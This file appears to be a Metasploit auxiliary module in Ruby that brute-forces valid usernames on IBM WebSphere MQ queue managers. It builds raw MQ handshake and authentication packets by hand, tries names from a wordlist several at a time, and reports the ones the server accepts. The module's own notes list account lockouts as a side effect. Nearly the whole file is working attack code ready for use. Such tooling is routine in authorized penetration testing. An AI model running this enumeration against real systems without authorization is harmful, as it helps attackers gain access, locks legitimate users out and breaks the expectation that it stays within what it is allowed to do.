##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary

  include Msf::Exploit::Remote::Tcp
  include Msf::Auxiliary::Scanner
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'IBM WebSphere MQ Login Check',
        'Description' => 'This module can be used to bruteforce usernames that can be used to connect to a queue manager. The name of a valid server-connection channel without SSL configured is required, as well as a list of usernames to try.',
        'Author' => [
          'Petros Koutroumpis' # Original module implementation
        ],
        'License' => MSF_LICENSE,
        'DefaultOptions' => { 'RPORT' => 1414 },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [IOC_IN_LOGS, ACCOUNT_LOCKOUTS],
          'Reliability' => []
        }
      )
    )
    register_options([
      OptInt.new('TIMEOUT', [true, 'The socket connect timeout in seconds', 5]),
      OptInt.new('CONCURRENCY', [true, 'The number of usernames to check concurrently', 10]),
      OptString.new('QUEUE_MANAGER', [true, 'Queue Manager name to use', '']),
      OptString.new('CHANNEL', [true, 'Channel to use', 'SYSTEM.ADMIN.SVRCONN']),
      OptString.new('PASSWORD', [false, 'Optional password to attempt with login']),
      OptPath.new('USERNAMES_FILE', [true, 'The file that contains a list of usernames. UserIDs are case insensitive!'])
    ])
  end

  def run_host(_ip)
    @usernames = []
    if datastore['CHANNEL'].length > 20
      fail_with(Failure::BadConfig, 'Channel name cannot be more than 20 characters.', abort: true)
    end
    if datastore['QUEUE_MANAGER'].length > 48
      fail_with(Failure::BadConfig, 'Queue Manager name cannot be more than 48 characters.', abort: true)
    end
    begin
      username_list
    rescue ::Msf::Auxiliary::Failed, ::Msf::Auxiliary::Scanner::AttemptFailed
      raise
    rescue ::Rex::ConnectionRefused => e
      print_error("Connection failed (#{e.message}): TCP port #{rport} is closed or not listening.")
      fail_with(Failure::Unreachable, 'TCP Port closed.')
    rescue ::Rex::ConnectionError, ::IOError, ::Timeout::Error, Errno::ECONNRESET => e
      print_error("Connection failed (#{e.message}): Check target reachability and TIMEOUT (#{datastore['TIMEOUT']}s).")
      fail_with(Failure::Unreachable, 'Connection Failed.')
    rescue StandardError => e
      elog('Error running IBM MQ login scan', error: e)
      fail_with(Failure::Unknown, e.message)
    end
    print_line
    if @usernames.empty?
      print_status('No valid users found.')
    else
      print_good("Valid usernames found: #{@usernames}")
      report_service(host: rhost, port: rport, proto: 'tcp', name: 'ibm-mq')
      report_note(
        host: rhost,
        port: rport,
        type: 'mq.usernames',
        data: { usernames: @usernames }
      )
      print_line
    end
  end

  def first_packet(channel, qm_name)
    init1 = "\x54\x53\x48\x20" +	# StructId
            "\x00\x00\x01\x0c" +	# MQSegmLen
            "\x01" + 				# ByteOrder
            "\x01" + 				# SegmType
            "\x31" + 				# CtlFlag1
            "\x00" + 				# CtlFlag2
            "\x00\x00\x00\x00\x00\x00\x00\x00" + # LUW Ident
            "\x00\x00\x01\x11" +	# Encoding
            "\x04\xb8" + 			# CCSID
            "\x00\x00" + 			# Reserved
            "\x49\x44\x20\x20" +	# StructId
            "\x0d" + 				# FAPLevel
            "\x26" + 				# CapFlag1
            "\x00" + 				# ECapFlag1
            "\x00" + 				# InierrFlg1
            "\x00\x00" + 			# ReserveD
            "\x00\x00" + 			# MaxMsgBtch
            "\x00\x00\x7f\xec" + 		# MaxTrSize
            "\x06\x40\x00\x00" + 		# MaxMsgSize
            "\x00\x00\x00\x00" + 		# SeqWrapVal
            channel +	# Channel Name
            "\x51" + 				# CapFlag2
            "\x00" + 				# ECapFlag2
            "\x04\xb8" +	# ccsid
            qm_name +	# Queue Manager Name
            "\x00\x00\x00\x01" +	# HBInterval
            "\x00\x8a" +	# EFLLength
            "\x00" +	# IniErrFlg2
            "\x00" +	# Reserved1
            "\x00\xff" +	# HdrCprsLst
            "\x00\xff\xff\xff\xff\xff\xff\xff" + # MsgCprsLst1
            "\xff\xff\xff\xff\xff\xff\xff\xff" + # MsgCprsLst2
            "\x00\x00" +	# Reserved2
            "\x00\x00\x00\x00" + 		# SSLKeyRst
            "\x00\x00\x00\x0a" + 		# ConvBySkt
            "\x08" + 				# CapFlag3
            "\x00" + 				# ECapFlag3
            "\x00\x00" +	# Reserved3
            "\x00\x00\x00\x00" + 		# ProcessId
            "\x00\x00\x00\x00" + 		# ThreadId
            "\x00\x00\x00\x1b" + 		# TraceId
            "MQMM09000000" +	# ProdId
            "MQMID" + "\x20" * 43 +	# MQM ID
            "\x00\x01\x00\x00\xff\xff\xff\xff" + # Unknown1
            "\xff\xff\xff\xff\xff\xff\xff\xff" + # Unknown2
            "\xff\xff\xff\xff\xf1\x18\xa6\x93" + # Unknown3
            "\x2b\x8a\x44\x3c\x67\x53\x73\x08"	# Unknown4
  end

  def second_packet(channel, qm_name)
    init2 = "\x54\x53\x48\x4d" +	# StructId
            "\x00\x00\x00\xf4" + 		# MQSegmLen
            "\x00\x00\x00\x01" + 		# Convers Id
            "\x00\x00\x00\x00" + 		# Request Id
            "\x02" + 				# ByteOrder
            "\x01" + 				# SegmType
            "\x31" + 				# CtlFlag1
            "\x00" + 				# CtlFlag2
            "\x00\x00\x00\x00\x00\x00\x00\x00" + # LUW Ident
            "\x11\x01\x00\x00" +	# Encoding
            "\xb5\x01" + 			# CCSID
            "\x00\x00" + 			# Reserved
            "\x49\x44\x20\x20" +	# StructId
            "\x0c" + 				# FAPLevel
            "\x26" + 				# CapFlag1
            "\x00" + 				# ECapFlag1
            "\x00" + 				# IniErrFlg1
            "\x00\x00" + 			# Reserved
            "\x00\x00" + 			# MaxMsgBtch
            "\xec\x7f\x00\x00" + 		# MaxTrSize
            "\x00\x00\x40\x00" + 		# MaxMsgSize
            "\x00\x00\x00\x00" + 		# SeqWrapVal
            channel +	# Channel Name
            "\x51" + 				# CapFlag2
            "\x00" + 				# ECapFlag2
            "\xb5\x01" +	# ccsid
            qm_name +	# Queue Manager Name
            "\x2c\x01\x00\x00" +	# HBInterval
            "\x8a\x00" +	# EFLLength
            "\x00" + 				# IniErrFlg2
            "\x00" + 				# Reserved1
            "\x00\xff" +	# HdrCprsLst
            "\x00\xff\xff\xff\xff\xff\xff" + 	# MsgCprsLst1
            "\xff\xff\xff\xff\xff\xff\xff" + 	# MsgCprsLst2
            "\xff\xff" + 			# MsgCprsLst3
            "\x00\x00" + 			# Reserved2
            "\x00\x00\x00\x00" + 		# SSLKeyRst
            "\x0a\x00\x00\x00" + 		# ConvBySkt
            "\x00" + 				# CapFlag3
            "\x00" + 				# ECapFlag3
            "\x00\x00" +	# Reserved3
            "\x00\x00\x00\x00" + 		# ProcessId
            "\x00\x00\x00\x00" + 		# ThreadId
            "\x1b\x00\x00\x00" + 		# TraceId
            "MQMM09000000" +	# ProdId
            "MQMID" + "\x20" * 43	# MQM ID
  end

  def send_userid(userid, uname)
    if datastore['PASSWORD'].nil?
      password = "\x00" * 12
    else
      raw_password = datastore['PASSWORD'].to_s
      if raw_password.length > 12
        print_warning('Passwords greater than 12 characters are unsupported. Truncating...')
        raw_password = raw_password[0, 12]
      end
      password = raw_password.ljust(12, "\x00")
    end
    vprint_status("Using password length: #{datastore['PASSWORD']&.length || 0}")

    send_userid = "\x54\x53\x48\x4d" +	# StructId
                  "\x00\x00\x00\xa8" + 		# MQSegmLen
                  "\x00\x00\x00\x01" + 		# Convers ID
                  "\x00\x00\x00\x00" + 		# Request ID
                  "\x02" + 				# Byte Order
                  "\x08" + 				# SegmType
                  "\x30" + 				# CtlFlag1
                  "\x00" + 				# CtlFlag2
                  "\x00\x00\x00\x00\x00\x00\x00\x00" + # LUW Ident
                  "\x11\x01\x00\x00" +	# Encoding
                  "\xb5\x01" + 			# CCSID
                  "\x00\x00" + 			# Reserved
                  "\x55\x49\x44\x20" +	# StructId
                  userid +	# UserId - Doesnt affect anything
                  password + # Password
                  uname +	# Long UID - This matters!
                  "\x00" +	# SID Len
                  "\x00" * 39	# Unknown
  end

  def start_conn(qm_name)
    start_conn = "\x54\x53\x48\x4d" +	# StructId
                 "\x00\x00\x01\x38" + 		# MQSegmLen
                 "\x00\x00\x00\x01" + 		# Convers ID
                 "\x00\x00\x00\x00" + 		# Request ID
                 "\x02" + 				# Byte Order
                 "\x81" + 				# SegmType
                 "\x30" + 				# CtlFlag1
                 "\x00" + 				# CtlFlag2
                 "\x00\x00\x00\x00\x00\x00\x00\x00" + # LUW Ident
                 "\x11\x01\x00\x00" +	# Encoding
                 "\xb5\x01" +	# CCSID
                 "\x00\x00" +	# Reserved
                 "\x00\x00\x01\x38" + 		# Reply Len
                 "\x00\x00\x00\x00" + 		# Compl Code
                 "\x00\x00\x00\x00" + 		# Reason Code
                 "\x00\x00\x00\x00" + 		# Object Hdl
                 qm_name +	# Queue Manager Name
                 "\x4d\x51\x20\x45\x78\x70\x6c" + 	# Appl Name
                 "\x6f\x72\x65\x72\x20\x39\x2e" + 	# Appl Name
                 "\x30\x2e\x30\x20\x20\x20\x20" + 	# Appl Name
                 "\x20\x20\x20\x20\x20\x20\x20" + 	# Appl Name
                 "\x1c\x00\x00\x00" +	# ApplType
                 "\x00" * 32 +	# AccntTok
                 "\x03\x00\x00\x00" + 		# MQCONNX
                 "\x00\x00\x00\x00" + 		# Options
                 "\x46\x43\x4e\x4f" + 		# Struct ID
                 "\x02\x00\x00\x00" + 		# Version
                 "\x00\x00\x00\x00" + 		# Option
                 "\x4d\x51\x4a\x42\x30\x39\x30" +	# msgid
                 "\x30\x30\x30\x30\x34" +	# msgid
                 "MQM" + "\x20" * 45 +	# MqmId
                 "\x00" * 68	# Unknown
  end

  def username_list
    username_data = get_usernames
    channel = datastore['CHANNEL'].ljust(20, "\x20")
    qm_name = datastore['QUEUE_MANAGER'].ljust(48, "\x20")
    timeout = datastore['TIMEOUT'].to_i
    mutex = Mutex.new

    until username_data.empty?
      threads = []
      1.upto(datastore['CONCURRENCY']) do
        this_username = username_data.shift
        next if this_username.nil?

        if this_username.length > 12
          print_error("Username '#{this_username}' must be 12 characters or less. Skipping.")
          next
        end

        threads << framework.threads.spawn("Module(#{refname})-#{rhost}:#{rport}", false, this_username) do |username|
          s = nil
          begin
            vprint_status("Sending request for #{username}...")
            uname = username.ljust(64, "\x20")
            userid = username.ljust(12, "\x20") # this doesn't make a difference
            s = connect(false, { 'RPORT' => rport, 'RHOST' => rhost })
            s.put(first_packet(channel, qm_name))
            first_response = read_tsh_segment(s, timeout)
            if first_response.nil?
              vprint_status("Incomplete or no TSH response received for #{username}. Try increasing timeout.")
              next
            end

            case first_response[-4..]
            when "\x00\x00\x00\x01"
              print_error("Channel '#{datastore['CHANNEL']}' does not exist; verify the CHANNEL option.")
              fail_with(Failure::NotFound, "Channel '#{datastore['CHANNEL']}' does not exist.")
            when "\x00\x00\x00\x02"
              print_error("Channel '#{datastore['CHANNEL']}' is not an MQI channel; set CHANNEL to a SVRCONN channel.")
              fail_with(Failure::BadConfig, 'Channel needs to be MQI type!')
            when "\x00\x00\x00\x18"
              print_error("Channel '#{datastore['CHANNEL']}' requires SSL, which this module does not support.")
              fail_with(Failure::BadConfig, "Channel '#{datastore['CHANNEL']}' requires SSL.")
            end

            s.put(second_packet(channel, qm_name))
            second_response = read_tsh_segment(s, timeout)
            if second_response.nil?
              vprint_status("Connection closed or incomplete TSH response before authentication for #{username}.")
              next
            end

            s.put(send_userid(userid, uname))
            s.put(start_conn(qm_name))
            data = read_tsh_segment(s, timeout)
            if data.nil?
              vprint_status("Incomplete or no authentication response received for #{username}. Try increasing timeout.")
              next
            end
            if data.bytesize >= 45 && data[41..44] == "\x00\x00\x00\x00"
              print_status("Found username: #{username}")
              mutex.synchronize { @usernames << username }
            end
          ensure
            disconnect(s) if s
          end
        end
      end
      join_threads(threads)
    end
  end

  def read_tsh_segment(sock, timeout)
    return nil if timeout <= 0

    deadline = Process.clock_gettime(Process::CLOCK_MONOTONIC) + timeout
    remaining = deadline - Process.clock_gettime(Process::CLOCK_MONOTONIC)
    return nil if remaining <= 0

    initial = sock.get_once(-1, remaining)
    return nil if initial.nil? || initial.empty?

    data = initial.dup
    return nil unless read_until_bytes(sock, data, 8, deadline)
    return nil unless data.start_with?('TSH')

    # MQ TSH header: 4-byte StructID ('TSH ' / 'TSHM') + 4-byte big-endian MQSegmLen (>= 28-byte header + 4-byte status/body)
    segm_len = data[4, 4].unpack1('N')
    return nil if segm_len < 32 || segm_len > 65_536
    return nil unless read_until_bytes(sock, data, segm_len, deadline)

    data[0, segm_len]
  rescue EOFError
    nil
  end

  def read_until_bytes(sock, data, target_len, deadline)
    while data.bytesize < target_len
      remaining = deadline - Process.clock_gettime(Process::CLOCK_MONOTONIC)
      return false if remaining <= 0

      chunk = sock.get_once(target_len - data.bytesize, remaining)
      return false if chunk.nil? || chunk.empty?

      data << chunk
    end
    true
  end

  def join_threads(threads)
    first_error = nil
    threads.each do |thr|
      thr.join
    rescue StandardError => e
      first_error ||= e
    end
    raise first_error if first_error
  end

  def get_usernames
    path = datastore['USERNAMES_FILE']
    if @common.nil? || @common_file != path
      data = File.binread(path)
      @common = data.split(/\r?\n/).reject(&:empty?).uniq
      @common_file = path
    end
    @common.dup
  rescue Errno::ENOENT, Errno::EACCES => e
    fail_with(Failure::BadConfig, "Unable to read USERNAMES_FILE '#{path}': #{e.message}", abort: true)
  end

end
